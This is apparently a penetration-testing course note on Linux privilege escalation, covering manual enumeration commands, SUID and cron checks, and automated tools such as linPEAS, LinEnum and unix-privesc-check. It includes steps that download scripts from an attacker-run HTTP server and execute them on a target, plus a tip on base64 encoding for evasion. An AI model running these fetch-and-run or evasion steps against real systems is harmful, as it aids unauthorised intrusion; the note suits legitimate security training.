## 🧬 18. Linux Privilege Escalation – Manual Enumeration

---
#### 🧪 LinPEAS
GitHub: https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS

##### 🧬 Execution:
```bash
wget http://192.168.45.223:8000/linpeas.sh
```
```
chmod +x linpeas.sh
./linpeas.sh > linpeas.txt
```

- One of the most comprehensive tools for Linux privesc
- Covers binary capabilities, SUID, sudo, PATH hijacking, etc.
- Color-coded and grep-friendly

----
### 🔍 18.1. Enumerating Linux

#### 🧠 Goals:
- Understand user/file privileges
- Perform manual enum
- Identify misconfigs, services, versions

---

## 🔐 18.1.1. Linux File & User Privileges

- Everything is a file in Linux.
- Permissions: `r` (read), `w` (write), `x` (execute)
- For: `owner | group | others`

```bash
ls -l /etc/shadow
```

Example:
```
-rw-r----- 1 root shadow 1751 /etc/shadow
```

---

## 🔎 18.1.2. Manual Enumeration

### 👤 Check user context
```bash
id
whoami
```

### 👥 List users
```bash
cat /etc/passwd
```

### 💻 Get hostname
```bash
hostname
```

### 🧠 OS & Kernel Info
```bash
cat /etc/issue
cat /etc/os-release
uname -a
```

---

## 🔄 Running Processes
```bash
ps aux
```

---

## 🌐 Networking

### 📡 Interfaces
```bash
ip a
```

### 🛣️ Routes
```bash
routel
```

### 🔌 Connections/Listening Ports
```bash
ss -anp
```

---

## 🔥 Firewall Rules
```bash
cat /etc/iptables/rules.v4
```

---

## ⏰ Scheduled Tasks (cron)

### 📋 List all
```bash
ls -lah /etc/cron*
```

```
┌──(student㉿39cd1d664612)-[~]
└─$ grep -r "/var/archives/archive.sh" /etc/
grep: /etc/security/opasswd: Permission denied
grep: /etc/shadow: Permission denied
grep: /etc/gshadow: Permission denied
grep: /etc/shadow-: Permission denied
grep: /etc/.pwd.lock: Permission denied
/etc/cron.hourly/archiver:/var/archives/archive.sh
grep: /etc/gshadow-: Permission denied
grep: /etc/exim4/passwd.client: Permission denied
grep: /etc/ssh/ssh_host_ecdsa_key: Permission denied
grep: /etc/ssh/ssh_host_rsa_key: Permission denied
grep: /etc/ssh/ssh_host_ed25519_key: Permission denied
grep: /etc/sudoers: Permission denied
grep: /etc/sudoers.d/README: Permission denied
grep: /etc/ssl/private: Permission denied

```
### 👤 Per-user
```bash
crontab -l
```

### 👑 Root (via sudo)
```bash
sudo crontab -l
```

---

## 📦 Installed Packages
```bash
dpkg -l     # Debian
rpm -qa     # RHEL/CentOS
```

---

## 🔐 Insecure File Permissions

### 🔍 World Writable Directories
```bash
find / -writable -type d 2>/dev/null
```

### 🔎 SUID Binaries
```bash
find / -perm -u=s -type f 2>/dev/null
```

---

## 💽 Drives, Mounts & Partitions

### 📦 Mounted drives
```bash
mount
```

### 📂 Boot-time config
```bash
cat /etc/fstab
```

### 💽 All partitions
```bash
lsblk
```

---

## 🧩 Kernel Modules & Drivers

### 🔍 Loaded modules
```bash
lsmod
```

### 📄 Module Info
```bash
/sbin/modinfo <module_name>
```

---

## 🔗 Reference Cheat Sheets
- [g0tmi1k’s Linux Privesc](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [PayloadsAllTheThings - Linux Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation)
- [HackTricks Linux Escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)

---

## ✅ Summary Table

| Enum Type | Command |
|-----------|---------|
| Whoami | `id`, `whoami` |
| Users | `cat /etc/passwd` |
| OS Info | `uname -a`, `cat /etc/os-release` |
| Processes | `ps aux` |
| Net Interfaces | `ip a` |
| Open Ports | `ss -anp` |
| Firewall Rules | `cat /etc/iptables/rules.v4` |
| Cron | `ls /etc/cron*`, `crontab -l` |
| SUID Bins | `find / -perm -u=s -type f` |
| Drives | `mount`, `lsblk` |

---

## ⚙️ 18.1.3. Automated Enumeration

Automated tools help streamline Linux privilege escalation by quickly scanning for misconfigurations, weak permissions, and other exploitable conditions.

---

### 🛠️ Tool: `unix-privesc-check`

#### 📍 Location (Kali default):
```
/usr/bin/unix-privesc-check
```

#### 📖 Usage:
```bash
unix-privesc-check             # Help screen
unix-privesc-check standard    # Fast scan
unix-privesc-check detailed    # Deeper scan (slow)
```

- `standard` mode: Speed-optimized, fewer false positives
- `detailed` mode: Includes open file handles, called files, symbolic links, etc.

#### ▶️ Execution (target machine):
```bash
./unix-privesc-check standard > output.txt
```

#### 📌 Example Output:
```
Checking for writable config files
############################################
WARNING: /etc/passwd is a critical config file. World write is set for /etc/passwd
```

If `/etc/passwd` is world-writable, attacker can **add a root user** manually.

---

### 🧰 Other Automated Tools

#### 🔎 LinEnum
GitHub: https://github.com/rebootuser/LinEnum

##### 🧪 Execution:
```bash
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
chmod +x LinEnum.sh
./LinEnum.sh > linenum.txt
```

- Checks SUID/GUID binaries, crons, services, passwords in scripts, world-writable files, etc.

---
---

### ⚠️ Reminder

> 🔍 **Automated tools are helpful, but not perfect.**
- Manual enumeration still necessary for one-off misconfigs
- Always validate tool output manually
- Don’t miss context-specific edge cases

---

### 🧠 Pro Tip
Transfer these tools via:
```bash
scp, wget, curl, python3 -m http.server
```

Or use base64 encoding for evasion and upload via echo/decode chain.

---

### 📎 Quick Transfer Tip
```bash
python3 -m http.server 80
wget http://<attacker-ip>/linpeas.sh
```

---

### 🔗 References
- [unix-privesc-check (pentestmonkey)](http://pentestmonkey.net/tools/unix-privesc-check)
- [LinEnum GitHub](https://github.com/rebootuser/LinEnum)
- [PEASS-ng / linPEAS GitHub](https://github.com/carlospolop/PEASS-ng)

---

